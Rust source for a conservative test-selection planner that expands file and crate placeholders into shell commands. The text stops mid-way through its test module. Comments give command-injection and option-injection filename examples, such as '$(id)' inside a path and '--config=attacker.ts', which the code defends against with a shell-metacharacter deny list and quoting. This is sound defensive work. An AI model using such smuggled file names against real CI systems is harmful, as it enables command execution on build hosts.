//! Conservative test-target selection planner.
//!
//! Given the set of changed files and a project's `checks` contract, this module
//! decides, for each check, whether it applies and exactly what command to run.
//! It is a pure function of its arguments: the checks, the inputs resolved from
//! the sealed tree ([`ResolvedInputs`], which carries the tree-derived workspace
//! graph), the change set, and the toolchain identity the caller expects. It
//! spawns no process, reads no filesystem, touches no cache, and does no
//! streaming; the `planner_purity` source audit holds that line.
//!
//! ## Conservatism is the load-bearing rule
//!
//! Over-including targets only wastes work; UNDER-including risks skipping a
//! check that should have run. So whenever `{targets}` resolution is uncertain
//! (the tree's Rust graph did not derive, a changed file maps to no member, or
//! the manifests declare something the graph does not model), the planner
//! degrades the placeholder to an empty string — running the command as a
//! whole-suite full run — rather than guessing a narrow set.

use std::collections::{BTreeSet, HashMap};

use crate::config::project_settings::CheckCommand;
use crate::execution::inputs::{InputSelector, ResolvedInputs, RustCompileProof};
use cairn_core_base::jj::GraphFileChange;

/// Placeholder in a `related`-mode command, substituted with the relevant
/// changed files.
const CHANGED_FILES_PLACEHOLDER: &str = "{changedFiles}";
/// Placeholder substituted with the resolved crate-graph target arguments
/// (e.g. `-p crateA -p crateB`).
pub(crate) const TARGETS_PLACEHOLDER: &str = "{targets}";

/// Resolve the check's declared whole-suite command.
///
/// An explicit command is authoritative and never falls back to the selective
/// command when invalid. Without one, recover the whole-suite command only from
/// a safely placed trailing selector; placeholder-free commands already run in
/// full.
pub(crate) fn whole_suite_command(check: &CheckCommand) -> Result<String, String> {
    if let Some(explicit) = check.full_command.as_deref() {
        if explicit.trim().is_empty() {
            return Err("fullCommand must not be empty".to_string());
        }
        if explicit != explicit.trim() {
            return Err("fullCommand must not have leading or trailing whitespace".to_string());
        }
        if [CHANGED_FILES_PLACEHOLDER, TARGETS_PLACEHOLDER]
            .iter()
            .any(|placeholder| explicit.contains(placeholder))
        {
            return Err("fullCommand must not contain selector placeholders".to_string());
        }
        if !shell_command_is_well_formed(explicit) {
            return Err("fullCommand has malformed shell quoting or escaping".to_string());
        }
        return Ok(explicit.to_string());
    }

    let template = &check.command;
    for placeholder in [CHANGED_FILES_PLACEHOLDER, TARGETS_PLACEHOLDER] {
        if template.contains(placeholder) {
            if !placeholder_is_expandable(template, placeholder) {
                return Err(format!(
                    "{placeholder} is not in the supported trailing selector position"
                ));
            }
            return Ok(substitute(template, placeholder, "").trim().to_string());
        }
    }
    Ok(template.to_string())
}

fn contains_selector_placeholder(command: &str) -> bool {
    [CHANGED_FILES_PLACEHOLDER, TARGETS_PLACEHOLDER]
        .iter()
        .any(|placeholder| command.contains(placeholder))
}

fn shell_command_is_well_formed(command: &str) -> bool {
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    for c in command.chars() {
        if c == '\0' {
            return false;
        }
        if escaped {
            escaped = false;
            continue;
        }
        match c {
            '\\' if !in_single => escaped = true,
            '\'' if !in_double => in_single = !in_single,
            '"' if !in_single => in_double = !in_double,
            _ => {}
        }
    }
    !in_single && !in_double && !escaped
}

/// Whether a planned run covers the whole check or a selected subset.
///
/// The inheritance step needs this distinction: a `Full` run establishes the
/// authoritative status for every target, while a `Partial` run only refreshes
/// the selected subset and leaves the rest to inherit from a baseline.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum CheckScope {
    Full,
    Partial,
}

/// How much of a suite a check request asks to run.
///
/// The default is the change's own selection: a request on a branch revision
/// plans what that branch's review lane would run, against the merge-base of
/// the judged commit with its integration target, and runs only that. A
/// revision its target already contains has no change to select from, so it
/// runs the whole suite, as does a request that names `Full`. The planner's
/// own widening (a check whose inputs the change misses, a placeholder it
/// cannot narrow) still lands on the whole suite, by the plan's decision.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum RequestedSelection {
    #[default]
    Related,
    Full,
}

impl RequestedSelection {
    /// The stored form: `None` for the default, so a row filed before the
    /// column existed reads as the default it was filed under.
    pub fn stored(self) -> Option<&'static str> {
        match self {
            Self::Related => None,
            Self::Full => Some("full"),
        }
    }

    pub fn from_stored(stored: Option<&str>) -> Self {
        match stored {
            Some("full") => Self::Full,
            _ => Self::Related,
        }
    }
}

/// Which of a check's two learned resource profiles a run is placed by
/// (`narrowMemoryClass` in docs/checks.md). Heavy is the check's own profile
/// and every run's default; narrow is proven per run
/// ([`crate::execution::inputs::ResolvedInputs::memory_class`]).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum MemoryClass {
    #[default]
    Heavy,
    Narrow,
}

/// What an ad-hoc Rust compile's crate graph proves about its memory class.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum CompileClosure {
    Narrow,
    Reaches(String),
    Unprovable,
}

impl CompileClosure {
    pub(crate) fn memory_class(&self) -> MemoryClass {
        match self {
            Self::Narrow => MemoryClass::Narrow,
            Self::Reaches(_) | Self::Unprovable => MemoryClass::Heavy,
        }
    }
}

impl MemoryClass {
    pub(crate) fn as_str(self) -> &'static str {
        match self {
            MemoryClass::Heavy => "heavy",
            MemoryClass::Narrow => "narrow",
        }
    }
}

/// The decision for a single check: whether it applies to this change set and,
/// if so, the concrete command to run and whether that run is full or partial.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CheckPlan {
    /// Mutable populated inputs cannot vouch for another execution.
    #[serde(default = "workspace_reuse_default")]
    pub(crate) workspace_inputs_reusable: bool,
    /// The check's name (its key in the `checks` map).
    pub(crate) name: String,
    /// Whether this check applies to the change set. A check that does not apply
    /// is skipped by the cadences; its `command` is the check's whole-suite
    /// command and its `scope` is `Full`.
    pub(crate) applies: bool,
    /// The concrete command to run. Unless `config_error` is set, it never
    /// contains a `{changedFiles}`/`{targets}` placeholder: a selective plan has
    /// it substituted, any other selector plan carries the whole-suite command,
    /// and a placeholder-free plan carries its command as declared.
    pub(crate) command: String,
    /// Whether `command` runs the whole check or a selected subset.
    pub(crate) scope: CheckScope,
    /// Process-wide admission class used immediately before process spawn.
    pub(crate) resource_class: crate::config::project_settings::CheckResourceClass,
    /// Environment variables whose values can change this check's verdict.
    /// Includes variables automatically required by the check runtime.
    pub(crate) verdict_environment_names: Vec<String>,
    /// Platforms whose observations the project accepts as this check's verdict.
    pub(crate) verdict_platforms: Vec<String>,
    /// The runtime this plan's verdict is about: each toolchain the check
    /// declares in its executor requirements, paired with the version a check
    /// launched in the planned checkout resolves
    /// ([`crate::execution::check_identity::expected_verdict_runtime`]). A
    /// stored verdict answers this plan only if it was produced under exactly
    /// these versions; a fresh one records the versions its own run measured
    /// for the same instruments.
    pub(crate) verdict_runtime: Vec<(String, String)>,
    /// Why the lane cannot answer a different evaluation by key.
    #[serde(default)]
    pub(crate) reuse_refusal: Option<String>,
    /// The machines whose observations may answer this plan, when a request
    /// named one. `None` admits any machine on a trusted platform; an empty
    /// list admits none, which is the honest answer for a name nothing this
    /// runner knows of carries.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub(crate) verdict_executor_ids: Option<Vec<String>>,
    /// Set when the check's DECLARATION cannot be expanded safely, which makes
    /// the check unrunnable rather than merely un-narrowed.
    ///
    /// There is no honest command to run in that case. Deleting the placeholder
    /// would fabricate one the project never declared — `tool --files
    /// "{changedFiles}"` would become `tool --files ""`, which is not that tool's
    /// whole-suite form and may select nothing — and reporting a full run over a
    /// possibly-empty selection is exactly the vacuous green the checks contract
    /// exists to prevent. So the runner executes nothing, caches nothing (this is
    /// a property of the config, not of the tree), and reports the check failed
    /// with this diagnostic.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub(crate) config_error: Option<String>,
    /// The resource profile this run is placed by. Narrow only for a selective
    /// `{changedFiles}` run its check's `narrowMemoryClass` proves small.
    #[serde(default)]
    pub(crate) memory_class: MemoryClass,
}

impl CheckPlan {
    pub(crate) fn allows_key_reuse(&self) -> bool {
        self.workspace_inputs_reusable && self.reuse_refusal.is_none()
    }
}

fn workspace_reuse_default() -> bool {
    true
}

/// Workspace configuration is an input even when no code path changed. Reconsider
/// every cadence candidate and let its sealed effective-input reuse key answer
/// whether execution is needed. A code-excluded plan already carries its honest
/// whole-suite command and Full scope; never fabricate a selective empty run.
pub(crate) fn consider_workspace_inputs(plans: &mut [CheckPlan]) {
    for plan in plans {
        plan.applies = true;
    }
}

/// Plan every check against a change set.
///
/// Returns one [`CheckPlan`] per check, ordered by check name for determinism
/// (the input is an unordered map). `inputs` carries each check's resolved
/// input set — the SAME object the cache key is derived from, so applicability
/// and keying cannot disagree about what a check's inputs are — and the
/// tree-derived Rust graph `{targets}` is resolved over. `expected_toolchain`
/// is the identity the caller probed for the checkout these plans run in
/// (`check_identity::expected_planning_toolchain`).
pub(crate) fn plan_checks(
    checks: &HashMap<String, CheckCommand>,
    inputs: &ResolvedInputs,
    changed_files: &[GraphFileChange],
    expected_toolchain: &str,
) -> Vec<CheckPlan> {
    let mut plans: Vec<CheckPlan> = checks
        .iter()
        .map(|(name, check)| plan_one(name, check, inputs, changed_files, expected_toolchain))
        .collect();
    plans.sort_by(|a, b| a.name.cmp(&b.name));
    plans
}

/// The plan for a check whose declaration puts its placeholder somewhere the
/// expansion contract cannot cover.
///
/// The command is carried through VERBATIM, for display only — it is never run.
/// The contract supports one shape, and a declaration outside it has no derivable
/// whole-suite form: the uncertain-`{targets}` fallback works only because
/// dropping a trailing unquoted ` {targets}` restores the declared base command,
/// which is not true of any other position.
fn unexpandable_plan(
    name: &str,
    check: &CheckCommand,
    placeholder: &str,
    expected_toolchain: &str,
) -> CheckPlan {
    let error = format!(
        "check {name:?} declares {placeholder} in a position the expansion contract \
         does not support. It must appear exactly once, as the final \
         whitespace-delimited token of a single simple command, outside every quote, \
         escape, comment, and shell operator. Nothing was run: there is no whole-suite \
         form of this command to fall back to."
    );
    log::warn!("{error}");
    let runtime = crate::execution::check_identity::verdict_runtime(check);
    CheckPlan {
        workspace_inputs_reusable: true,
        name: name.to_string(),
        applies: true,
        command: check.command.clone(),
        scope: CheckScope::Full,
        resource_class: check.resource_class,
        verdict_environment_names: crate::execution::check_identity::verdict_environment_names(
            check,
        ),
        verdict_platforms: crate::execution::check_identity::verdict_platforms(check),
        verdict_runtime: crate::execution::check_identity::expected_verdict_runtime(
            &runtime,
            expected_toolchain,
        ),
        reuse_refusal: runtime.reuse_refusal().map(str::to_owned),
        verdict_executor_ids: None,
        config_error: Some(error),
        memory_class: MemoryClass::Heavy,
    }
}

/// Plan a single check. Split out so the per-check rules read top-to-bottom.
fn plan_one(
    name: &str,
    check: &CheckCommand,
    inputs: &ResolvedInputs,
    changed_files: &[GraphFileChange],
    expected_toolchain: &str,
) -> CheckPlan {
    let selector = inputs.for_check(name);
    let runtime = crate::execution::check_identity::verdict_runtime(check);
    let verdict_runtime =
        || crate::execution::check_identity::expected_verdict_runtime(&runtime, expected_toolchain);
    // An un-narrowed plan never carries a raw selector template: a placeholder
    // that reaches the shell unexpanded is a literal token the runner reads as a
    // file belonging to nothing, so it runs zero tests. A selector check carries
    // its whole-suite command instead, and one with no whole-suite form is
    // unrunnable. A placeholder-free command already IS a full run and runs as
    // declared; its `fullCommand` belongs to full-tree evaluations, which resolve
    // it themselves (`resolve_full_tree_plans`).
    let full_plan = |scope: CheckScope, applies: bool| {
        let (command, config_error) = if !contains_selector_placeholder(&check.command) {
            (check.command.clone(), None)
        } else {
            match whole_suite_command(check) {
                Ok(command) => (command, None),
                Err(error) => (
                    check.command.clone(),
                    Some(format!(
                        "check {name:?} cannot resolve a whole-suite command: {error}"
                    )),
                ),
            }
        };
        CheckPlan {
            workspace_inputs_reusable: true,
            name: name.to_string(),
            applies,
            command,
            scope,
            resource_class: check.resource_class,
            verdict_environment_names: crate::execution::check_identity::verdict_environment_names(
                check,
            ),
            verdict_platforms: crate::execution::check_identity::verdict_platforms(check),
            verdict_runtime: verdict_runtime(),
            reuse_refusal: runtime.reuse_refusal().map(str::to_owned),
            verdict_executor_ids: None,
            config_error,
            memory_class: MemoryClass::Heavy,
        }
    };

    // An invalid DECLARATION is unrunnable, not merely un-narrowed: there is no
    // honest input set to key a verdict by. Same treatment as an unexpandable
    // placeholder — nothing runs, nothing caches, the diagnostic is the failure.
    if let Some(error) = selector.config_error() {
        let error = format!("check {name:?} {error}");
        log::warn!("{error}");
        return CheckPlan {
            verdict_executor_ids: None,
            config_error: Some(error),
            ..full_plan(CheckScope::Full, true)
        };
    }

    // Coarse gate: does this check apply at all? A check that declares no inputs
    // is triggered by any change; one whose inputs resolved is triggered only by
    // a change intersecting them. A DECLARED selector that would not resolve (an
    // invalid glob, an underivable closure) cannot prove non-application, so it
    // applies and runs its whole-suite command.
    let matched: Vec<String> = if selector.narrows() {
        let matched = matched_change_paths(selector, changed_files);
        if matched.is_empty() {
            return full_plan(CheckScope::Full, false);
        }
        matched
    } else if selector.is_declared() {
        return full_plan(CheckScope::Full, true);
    } else {
        if changed_files.is_empty() {
            return full_plan(CheckScope::Full, false);
        }
        matched_change_paths(selector, changed_files)
    };

    // The check applies. Selectivity is expressed by a placeholder inside the
    // command — the placeholder *is* the selector, and its resolver is implied.
    if check.command.contains(CHANGED_FILES_PLACEHOLDER) {
        // `{changedFiles}` → the impact-matched changed files, expanded only where
        // the declaration puts the placeholder somewhere expansion is inert.
        if !placeholder_is_expandable(&check.command, CHANGED_FILES_PLACEHOLDER) {
            return unexpandable_plan(name, check, CHANGED_FILES_PLACEHOLDER, expected_toolchain);
        }
        let command = substitute(
            &check.command,
            CHANGED_FILES_PLACEHOLDER,
            &join_args_encoded(matched.iter().map(String::as_str), encode_path_token),
        );
        CheckPlan {
            workspace_inputs_reusable: true,
            name: name.to_string(),
            applies: true,
            command,
            scope: CheckScope::Partial,
            resource_class: check.resource_class,
            verdict_environment_names: crate::execution::check_identity::verdict_environment_names(
                check,
            ),
            verdict_platforms: crate::execution::check_identity::verdict_platforms(check),
            verdict_runtime: verdict_runtime(),
            reuse_refusal: runtime.reuse_refusal().map(str::to_owned),
            verdict_executor_ids: None,
            config_error: None,
            memory_class: inputs.memory_class(check, &matched),
        }
    } else if check.command.contains(TARGETS_PLACEHOLDER) {
        if !placeholder_is_expandable(&check.command, TARGETS_PLACEHOLDER) {
            return unexpandable_plan(name, check, TARGETS_PLACEHOLDER, expected_toolchain);
        }
        // `{targets}` → the workspace members the matched files affect, read
        // from the sealed tree's own Rust graph. On uncertain resolution the
        // placeholder degrades to an empty string, which naturally runs the
        // whole suite (a conservative full run).
        match inputs.affected_rust_members(&matched) {
            Some(targets) if !targets.is_empty() => {
                // Member names come from `[package] name`, so they are bare
                // words and never option-shaped; they need quoting only as a
                // uniform belt-and-braces pass, not path disambiguation.
                let args = join_args(
                    targets
                        .iter()
                        .flat_map(|c| ["-p", c.as_str()])
                        .collect::<Vec<_>>(),
                );
                let command = substitute(&check.command, TARGETS_PLACEHOLDER, &args);
                CheckPlan {
                    workspace_inputs_reusable: true,
                    name: name.to_string(),
                    applies: true,
                    command,
                    scope: CheckScope::Partial,
                    resource_class: check.resource_class,
                    verdict_environment_names:
                        crate::execution::check_identity::verdict_environment_names(check),
                    verdict_platforms: crate::execution::check_identity::verdict_platforms(check),
                    verdict_runtime: verdict_runtime(),
                    reuse_refusal: runtime.reuse_refusal().map(str::to_owned),
                    verdict_executor_ids: None,
                    config_error: None,
                    memory_class: MemoryClass::Heavy,
                }
            }
            _ => {
                let command = substitute(&check.command, TARGETS_PLACEHOLDER, "")
                    .trim()
                    .to_string();
                CheckPlan {
                    workspace_inputs_reusable: true,
                    name: name.to_string(),
                    applies: true,
                    command,
                    scope: CheckScope::Full,
                    resource_class: check.resource_class,
                    verdict_environment_names:
                        crate::execution::check_identity::verdict_environment_names(check),
                    verdict_platforms: crate::execution::check_identity::verdict_platforms(check),
                    verdict_runtime: verdict_runtime(),
                    reuse_refusal: runtime.reuse_refusal().map(str::to_owned),
                    verdict_executor_ids: None,
                    config_error: None,
                    memory_class: MemoryClass::Heavy,
                }
            }
        }
    } else {
        // No placeholder → run the command as-is (a full run).
        full_plan(CheckScope::Full, true)
    }
}

const RELATED_RUST_COMMAND: &str = "bun run test:rust {changedFiles}";

/// The rust-lint lane, whose script compiles the same whole-workspace
/// configuration whatever the change ([`ResolvedInputs::rust_lint_workspace_members`]).
const RUST_LINT_COMMAND: &str = "bun run check:rust";

pub(crate) fn can_prove_rust_compile(command: &str) -> bool {
    command == RELATED_RUST_COMMAND
        || command == RUST_LINT_COMMAND
        || command.starts_with("cargo ")
        || command.starts_with("cd src-tauri && cargo ")
}

/// The crates a measured command compiled some target of in `tree`, whatever
/// change it ran for: the rust-lint workspace, or a declarative cargo
/// invocation. A related run's selection depends on its diff, so it proves
/// nothing here.
pub(crate) fn command_compiled_crates(
    command: &str,
    inputs: &ResolvedInputs,
    tree: &crate::execution::inputs::TreeSnapshot<'_>,
) -> Option<BTreeSet<String>> {
    if command == RUST_LINT_COMMAND {
        return inputs.rust_lint_workspace_members(tree);
    }
    let cargo = declarative_cargo_roots(command, &inputs.rust_members()?)?;
    inputs
        .guaranteed_rust_compile(&cargo.roots, cargo.tests, tree)
        .map(|proof| proof.touched())
}

pub(crate) fn guaranteed_rust_compile(
    plan: &CheckPlan,
    check: &CheckCommand,
    inputs: &ResolvedInputs,
    changed: &[GraphFileChange],
    tree: &crate::execution::inputs::TreeSnapshot<'_>,
) -> Option<RustCompileProof> {
    if !plan.applies || plan.config_error.is_some() {
        return None;
    }
    if check.command == RUST_LINT_COMMAND {
        // Which targets clippy enables depends on features this proof does
        // not model, so it claims only that the lane reruns its own command.
        return (plan.command == RUST_LINT_COMMAND)
            .then(|| inputs.rust_lint_workspace_members(tree))
            .flatten()
            .map(|_| RustCompileProof {
                replays: Some(RUST_LINT_COMMAND.to_string()),
                ..RustCompileProof::default()
            });
    }
    let paths = matched_change_paths(inputs.for_check(&plan.name), changed);
    if check.command == RELATED_RUST_COMMAND {
        if !inputs.known_related_rust_runner(tree) {
            return None;
        }
        let expected = substitute(
            RELATED_RUST_COMMAND,
            CHANGED_FILES_PLACEHOLDER,
            &join_args_encoded(paths.iter().map(String::as_str), encode_path_token),
        );
        if plan.scope != CheckScope::Partial || plan.command != expected {
            return None;
        }
        let roots = inputs.direct_rust_source_owners(&paths, tree)?;
        return inputs.guaranteed_rust_compile(&roots, true, tree);
    }
    let mut cargo = declarative_cargo_roots(&plan.command, &inputs.rust_members()?)?;
    if contains_selector_placeholder(&check.command) {
        if plan.scope != CheckScope::Partial || !check.command.contains(TARGETS_PLACEHOLDER) {
            return None;
        }
        let direct = inputs.direct_rust_source_owners(&paths, tree)?;
        cargo.roots.retain(|root| direct.contains(root));
    }
    inputs.guaranteed_rust_compile(&cargo.roots, cargo.tests, tree)
}

/// The packages a declarative cargo invocation selects, and whether it builds
/// their library tests.
struct CargoSelection {
    roots: BTreeSet<String>,
    tests: bool,
}

fn declarative_cargo_roots(command: &str, members: &BTreeSet<String>) -> Option<CargoSelection> {
    let from_workspace = command.starts_with("cd src-tauri && ");
    let mut args = command
        .strip_prefix("cd src-tauri && ")
        .unwrap_or(command)
        .split_ascii_whitespace();
    if args.next()? != "cargo" {
        return None;
    }
    let mut tests = match args.next()? {
        "check" | "build" | "clippy" => false,
        "test" => true,
        _ => return None,
    };
    let mut manifest = false;
    let mut workspace = false;
    let mut selected = BTreeSet::new();
    let mut excluded = BTreeSet::new();
    while let Some(arg) = args.next() {
        match arg {
            "--manifest-path" if !manifest => {
                if args.next()?
                    != if from_workspace {
                        "Cargo.toml"
                    } else {
                        "src-tauri/Cargo.toml"
                    }
                {
                    return None;
                }
                manifest = true;
            }
            "--workspace" => workspace = true,
            "-p" | "--package" | "--exclude" => {
                let name = args.next()?;
                if !members.contains(name) {
                    return None;
                }
                if arg == "--exclude" {
                    excluded.insert(name.to_string());
                } else {
                    selected.insert(name.to_string());
                }
            }
            "--all-targets" | "--tests" => tests = true,
            "--lib"
            | "--locked"
            | "--offline"
            | "--frozen"
            | "--release"
            | "--all-features"
            | "--no-default-features" => {}
            "--features" | "--target" => {
                let value = args.next()?;
                if value.starts_with('-')
                    || !value.bytes().all(|b| {
                        b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b',' | b'/')
                    })
                {
                    return None;
                }
            }
            _ => return None,
        }
    }
    if !(from_workspace || manifest) {
        return None;
    }
    if workspace && selected.is_empty() {
        selected = members.difference(&excluded).cloned().collect();
    } else if workspace || !excluded.is_empty() {
        return None;
    }
    (!selected.is_empty()).then_some(CargoSelection {
        roots: selected,
        tests,
    })
}

/// The changed paths a check's branch selection is planned from: every
/// candidate path that triggers it, or every one for a check whose inputs do
/// not narrow. A path only its `mainImpact` matches is left out, so a change
/// confined to those leaves a branch lane not applicable.
pub(crate) fn matched_change_paths(
    selector: &InputSelector,
    changed_files: &[GraphFileChange],
) -> Vec<String> {
    let paths = all_candidate_paths(changed_files);
    if selector.narrows() {
        paths
            .into_iter()
            .filter(|path| selector.triggers(path))
            .collect()
    } else {
        paths
    }
}

/// Whether a change moves a check's key, `mainImpact` included: what main's
/// cadence answers to, where a branch lane answers to [`matched_change_paths`].
pub(crate) fn keyed_by_change(selector: &InputSelector, changed_files: &[GraphFileChange]) -> bool {
    all_candidate_paths(changed_files)
        .iter()
        .any(|path| selector.matches(path))
}

/// Every candidate path across the change set, deduped and sorted. A rename
/// contributes both its new and previous path so a file moved out of a crate
/// still counts against that crate.
fn all_candidate_paths(changed_files: &[GraphFileChange]) -> Vec<String> {
    let mut set: BTreeSet<String> = BTreeSet::new();
    for change in changed_files {
        set.insert(change.path.clone());
        if let Some(prev) = &change.previous_path {
            set.insert(prev.clone());
        }
    }
    set.into_iter().collect()
}

/// The content identity of the tree entries a check's selector selects — its
/// "input hash". `entries` are `(path, blob_id)` pairs from the sealed tree; the
/// matching subset is hashed (sorted for order-independence) so the value changes
/// iff a matching file's content changes or the matched path set changes. The
/// predicate is the SAME [`InputSelector`] the application gate above consults,
/// so there is exactly one answer in the codebase to "is this file an input of
/// this check"; the key reads all of it, `mainImpact` included, where a branch
/// lane's gate reads only its trigger. An unresolvable selector conservatively
/// includes every entry (over-invalidate, never a false reuse).
pub(crate) fn check_input_hash(entries: &[(String, String)], selector: &InputSelector) -> String {
    cairn_common::check_slice::selection_hash(selected_entries(entries, selector))
}

/// The `(path, blob)` entries `selector` takes from a tree listing, sorted.
///
/// The one selection both [`check_input_hash`] and the impact slice
/// (`execution::impact_slice`) are built from, so a `tree: impact` check sees
/// exactly the entries its cache key hashes and the two cannot drift.
pub(crate) fn selected_entries<'a>(
    entries: &'a [(String, String)],
    selector: &InputSelector,
) -> Vec<&'a (String, String)> {
    cairn_common::check_slice::selected_entries(entries, |path| selector.matches(path))
}

pub(crate) use cairn_common::check_slice::build_glob_set;

// ## The placeholder expansion contract
//
// A `{changedFiles}`/`{targets}` placeholder expands to a list of shell WORDS,
// and the values it expands to are not the project's to choose: `{changedFiles}`
// carries repository paths, and a path is named by whoever committed the file.
// The assembled command runs through `bash -c` and, per
// `Fleet::CHECK_CADENCE_SANDBOX_MODE`, unconfined — so expansion is a security
// boundary, not a formatting detail.
//
// Two separate things have to hold, because quoting alone secures neither:
//
// 1. Position (declaration-controlled). Single-quoting produces a shell
//    FRAGMENT, and a fragment is only inert where the shell is not already
//    quoting. Inside double quotes `"'src/$(id).ts'"` still substitutes, because
//    single quotes carry no meaning there. So the placeholder is expanded only
//    where its contract holds: exactly once, whitespace-delimited, at the end of
//    the command, outside any quoting or escape. That position comes from the
//    project's declared config in the live main checkout, so validating it is a
//    check on the declaration, never on attacker input.
// 2. Value (attacker-controlled). Within a position proven unquoted, a
//    single-quoted token is inert; and a token that would otherwise read as an
//    OPTION rather than a path is disambiguated, since quoting cannot help there
//    (`'-x'` and `-x` reach `argv` identically).
//
// A declaration that violates (1) is a configuration bug rather than an attack.
// It has no derivable whole-suite form, so the plan is refused with a
// `config_error` and nothing runs (see `unexpandable_plan`), unless an explicit
// `fullCommand` supplies the whole suite for a plan that does not expand.

/// Whether `template` uses `placeholder` in the one position the expansion
/// contract defines, and may therefore be expanded at all.
///
/// Requires: a non-empty literal head, exactly one occurrence, a whitespace
/// boundary before it, nothing but whitespace after it, and a prefix that leaves
/// the shell outside every quote and escape. Anything else — `tool --files
/// "{changedFiles}"`, `tool --files={changedFiles}`, `tool {targets} --release` —
/// fails closed.
fn placeholder_is_expandable(template: &str, placeholder: &str) -> bool {
    let Some(index) = template.find(placeholder) else {
        return false;
    };
    let (head, tail) = (&template[..index], &template[index + placeholder.len()..]);

    // Exactly one occurrence: a second one would expand the selector twice.
    if tail.contains(placeholder) {
        return false;
    }
    // Trailing, so no declared literal can be absorbed into the expansion.
    if !tail.trim().is_empty() {
        return false;
    }
    // A literal head anchors the command; a bare placeholder has no program.
    if head.trim().is_empty() {
        return false;
    }
    // A whitespace boundary, so the expansion cannot concatenate onto a literal.
    if !head.ends_with(char::is_whitespace) {
        return false;
    }
    // No other selector in the head: expanding (or dropping) this one would
    // leave that one behind as a literal token, and only one can be the
    // trailing position the contract covers.
    if contains_selector_placeholder(head) {
        return false;
    }
    head_is_single_simple_command(head)
}

/// Whether `head` is one simple command that the expansion will extend with
/// ARGUMENTS — the only reading under which quoting the appended tokens means
/// anything.
///
/// Quote neutrality alone does not establish this. `tool # c\n ` and `tool ; `
/// are both quote-neutral, yet the first expands after a comment as a new
/// command and the second makes the first expanded token a command NAME rather
/// than an argument — handing execution to a path whoever committed it chose. So
/// every separator, operator, grouping, redirection, comment, and substitution is
/// rejected outside quotes, which leaves a single simple command by construction.
/// The scan doubles as the quote/escape check: it must also END outside every
/// quote and escape, or the appended token would land inside one.
fn head_is_single_simple_command(head: &str) -> bool {
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    for c in head.chars() {
        if escaped {
            escaped = false;
            continue;
        }
        match c {
            // A backslash escapes inside double quotes and when unquoted, but is
            // an ordinary character inside single quotes.
            '\\' if !in_single => escaped = true,
            '\'' if !in_double => in_single = !in_single,
            '"' if !in_single => in_double = !in_double,
            ';' | '&' | '|' | '\n' | '\r' | '(' | ')' | '<' | '>' | '#' | '$' | '`'
                if !in_single && !in_double =>
            {
                return false
            }
            _ => {}
        }
    }
    !in_single && !in_double && !escaped
}

/// Join expanded tokens into the command tail with `encode`. Only ever called
/// for a position [`placeholder_is_expandable`] has proven unquoted.
fn join_args_encoded<'a>(
    tokens: impl IntoIterator<Item = &'a str>,
    encode: impl Fn(&str) -> String,
) -> String {
    tokens.into_iter().map(encode).collect::<Vec<_>>().join(" ")
}

/// [`join_args_encoded`] for tokens that are not repository paths and so need no
/// option disambiguation.
fn join_args<'a>(tokens: impl IntoIterator<Item = &'a str>) -> String {
    join_args_encoded(tokens, shell_quote_token)
}

/// A repository path as one shell word that the receiving tool reads as a path
/// rather than as an option.
///
/// A committed file named `--config=attacker.ts` is a bare shell word, so no
/// amount of quoting stops the tool from parsing it as an option — that is an
/// `argv` problem, not a shell problem. `./` names the identical file and cannot
/// be read as an option. Only option-shaped paths are rewritten, so ordinary
/// paths stay byte-identical.
fn encode_path_token(path: &str) -> String {
    if path.starts_with('-') {
        return shell_quote_token(&format!("./{path}"));
    }
    shell_quote_token(path)
}

/// A token the shell parses as one literal word with no expansion: ordinary path
/// and identifier characters only. Deliberately excludes `~` (home expansion) and
/// every quoting, globbing, redirection, and control character.
fn is_bare_shell_word_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '/' | '+' | '=' | ':' | ',' | '@')
}

/// `token` as a single shell word: verbatim when it is already bare, otherwise
/// single-quoted with embedded single quotes escaped the POSIX way (`'\''`).
/// Inert only where the shell is not already quoting, which is why every caller
/// goes through [`placeholder_is_expandable`] first.
fn shell_quote_token(token: &str) -> String {
    if !token.is_empty() && token.chars().all(is_bare_shell_word_char) {
        return token.to_string();
    }
    format!("'{}'", token.replace('\'', r"'\''"))
}

fn substitute(template: &str, placeholder: &str, value: &str) -> String {
    template.replace(placeholder, value)
}

// ---------------------------------------------------------------------------
#[cfg(test)]
mod tests {
    use super::*;

    fn change(path: &str, status: &str) -> GraphFileChange {
        GraphFileChange {
            path: path.to_string(),
            previous_path: None,
            status: status.to_string(),
            additions: 1,
            deletions: 0,
        }
    }

    fn rename(from: &str, to: &str) -> GraphFileChange {
        GraphFileChange {
            path: to.to_string(),
            previous_path: Some(from.to_string()),
            status: "renamed".to_string(),
            additions: 0,
            deletions: 0,
        }
    }

    fn check(command: &str, impact: Option<&[&str]>) -> CheckCommand {
        CheckCommand {
            command: command.to_string(),
            full_command: None,
            impact: impact.map(|globs| globs.iter().map(|s| s.to_string()).collect()),
            scope: None,
            main_impact: Vec::new(),
            policy: crate::config::project_settings::CheckPolicy::Advisory,
            when: crate::config::project_settings::CheckWhen::Write,
            resource_class: crate::config::project_settings::CheckResourceClass::Shared,
            timeout: None,
            executor: None,
            verdict_environment: Vec::new(),
            verdict_platforms: None,
            fixes: false,
            base_relative: false,
            main_cadence: None,
            tree: Default::default(),
            narrow_memory_class: None,
            merge_queue: None,
        }
    }

    /// Every check's selector, resolved with no tree in hand — the glob and
    /// no-input cases these tests exercise resolve identically to production.
    fn inputs(checks: &HashMap<String, CheckCommand>) -> crate::execution::inputs::ResolvedInputs {
        crate::execution::inputs::ResolvedInputs::resolve(
            checks,
            &HashMap::new(),
            &crate::execution::inputs::TreeSnapshot::empty(),
        )
    }

    fn plan_for(check: CheckCommand, changed: &[GraphFileChange]) -> CheckPlan {
        let mut map = HashMap::new();
